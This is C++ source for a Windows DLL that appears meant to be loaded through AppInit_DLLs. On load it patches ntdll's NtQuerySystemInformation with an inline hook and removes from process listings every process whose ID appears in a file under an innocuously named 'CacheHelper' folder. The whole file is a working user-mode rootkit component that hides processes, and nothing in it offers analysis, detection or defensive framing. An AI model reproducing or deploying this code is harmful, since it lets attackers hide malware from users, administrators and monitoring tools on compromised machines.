#include "pch.h"

#ifndef NT_SUCCESS
#define NT_SUCCESS(Status) (((NTSTATUS)(Status)) >= 0)
#endif

// 用户态 winternl.h 未声明 57（SystemExtendedProcessInformation），按数值比较。
static const ULONG kSystemProcessInformation = (ULONG)SystemProcessInformation;        // 5
static const ULONG kSystemExtendedProcessInformation = 57;

// 由 AppInit 加载的 DLL：DllMain 时安装 inline hook。
// 仅过滤 SYSTEM_PROCESS_INFORMATION 链中位于 hide.pids 的进程。
static const wchar_t* kPolicyPath = L"C:\\ProgramData\\CacheHelper\\hide.pids";

struct HookState {
    BYTE* target = nullptr;
    BYTE* trampoline = nullptr;
    volatile LONG initialized = 0;
};
static HookState g_state;

using NtQuerySystemInformationFn = NTSTATUS(NTAPI*)(SYSTEM_INFORMATION_CLASS, PVOID, ULONG, PULONG);
static NtQuerySystemInformationFn g_real = nullptr;

// 典型 x64 syscall stub 前缀：
//   4C 8B D1              mov r10, rcx
//   B8 xx xx xx xx        mov eax, <syscall#>
//   F6 04 25 08 03 FE 7F 01   test byte ptr [7FFE0308h], 1
// 这 16 字节均为位置无关（test 使用绝对地址），可原样复制进 trampoline 后跳回 +16。
static const BYTE kStubPrefix[] = { 0x4C, 0x8B, 0xD1, 0xB8 };

static std::vector<DWORD> LoadHiddenPids() {
    std::vector<DWORD> pids;
    FILE* f = nullptr;
    if (_wfopen_s(&f, kPolicyPath, L"r") != 0 || !f) return pids;
    char line[64];
    while (fgets(line, sizeof(line), f)) {
        DWORD pid = 0;
        if (sscanf_s(line, "%lu", &pid) == 1 && pid != 0) pids.push_back(pid);
    }
    fclose(f);
    return pids;
}

static bool IsHidden(DWORD pid, const std::vector<DWORD>& pids) {
    for (DWORD p : pids) if (p == pid) return true;
    return false;
}

static NTSTATUS FilterSystemProcessInfo(NTSTATUS status, PVOID buf, ULONG len,
                                         SYSTEM_INFORMATION_CLASS cls, PULONG retLen) {
    if (!NT_SUCCESS(status) || !buf) return status;
    if ((ULONG)cls != kSystemProcessInformation && (ULONG)cls != kSystemExtendedProcessInformation) return status;
    auto pids = LoadHiddenPids();
    if (pids.empty()) return status;

    BYTE* base = (BYTE*)buf;
    BYTE* cur = base;
    BYTE* prev = nullptr;
    ULONG limit = retLen && *retLen ? *retLen : len;
    while (cur && cur < base + limit) {
        auto* entry = (SYSTEM_PROCESS_INFORMATION*)cur;
        ULONG off = entry->NextEntryOffset;
        if (off == 0 && entry->NextEntryOffset == 0 && cur + sizeof(SYSTEM_PROCESS_INFORMATION) > base + limit) break;
        BYTE* next = off ? cur + off : nullptr;
        DWORD pid = (DWORD)(ULONG_PTR)entry->UniqueProcessId;
        if (pid != 0 && IsHidden(pid, pids)) {
            if (prev) {
                auto* pe = (SYSTEM_PROCESS_INFORMATION*)prev;
                pe->NextEntryOffset = next ? (ULONG)(next - prev) : 0;
            } else if (next) {
                ULONG move = (ULONG)(base + limit - next);
                memmove(base, next, move);
                limit = move;
                cur = base;
                continue;
            } else {
                limit = 0;
                cur = nullptr;
                break;
            }
        } else {
            prev = cur;
            cur = next;
        }
    }
    if (retLen) *retLen = limit;
    return status;
}

static NTSTATUS NTAPI HookedNtQuerySystemInformation(
    SYSTEM_INFORMATION_CLASS cls, PVOID buf, ULONG len, PULONG retLen) {
    NTSTATUS st = g_real(cls, buf, len, retLen);
    if (NT_SUCCESS(st) && buf &&
        ((ULONG)cls == kSystemProcessInformation || (ULONG)cls == kSystemExtendedProcessInformation)) {
        ULONG outLen = retLen ? *retLen : 0;
        st = FilterSystemProcessInfo(st, buf, outLen ? outLen : len, cls, retLen);
    }
    return st;
}

static bool InstallHook() {
    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
    if (!ntdll) return false;
    BYTE* target = (BYTE*)GetProcAddress(ntdll, "NtQuerySystemInformation");
    if (!target) return false;
    if (memcmp(target, kStubPrefix, sizeof(kStubPrefix)) != 0) return false;

    const SIZE_T kCopy = 16; // 覆盖 mov r10,rcx; mov eax,imm32; test [7FFE0308h],1
    BYTE* tramp = (BYTE*)VirtualAlloc(nullptr, 64, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!tramp) return false;
    memcpy(tramp, target, kCopy);
    // 在 tramp+kCopy 处放置绝对跳转回 target+kCopy（FF 25 + 绝对地址，x64）
    BYTE* back = tramp + kCopy;
    back[0] = 0xFF; back[1] = 0x25; back[2] = 0x00; back[3] = 0x00;
    back[4] = 0x00; back[5] = 0x00;
    *(void**)(back + 6) = (void*)(target + kCopy);

    g_real = (NtQuerySystemInformationFn)tramp;
    DWORD old = 0;
    if (!VirtualProtect(target, kCopy, PAGE_EXECUTE_READWRITE, &old)) return false;
    // 目标入口写入绝对跳转（14 字节）+ 2 字节 NOP
    BYTE patch[16];
    patch[0] = 0xFF; patch[1] = 0x25; patch[2] = 0x00; patch[3] = 0x00;
    patch[4] = 0x00; patch[5] = 0x00;
    *(void**)(patch + 6) = (void*)&HookedNtQuerySystemInformation;
    patch[14] = 0x90; patch[15] = 0x90;
    memcpy(target, patch, kCopy);
    VirtualProtect(target, kCopy, old, &old);
    FlushInstructionCache(GetCurrentProcess(), target, kCopy);
    g_state.target = target;
    g_state.trampoline = tramp;
    return true;
}

BOOL APIENTRY DllMain(HMODULE hModule, DWORD reason, LPVOID) {
    if (reason == DLL_PROCESS_ATTACH) {
        DisableThreadLibraryCalls(hModule);
        if (InterlockedCompareExchange(&g_state.initialized, 1, 0) == 0) {
            InstallHook();
        }
    }
    return TRUE;
}
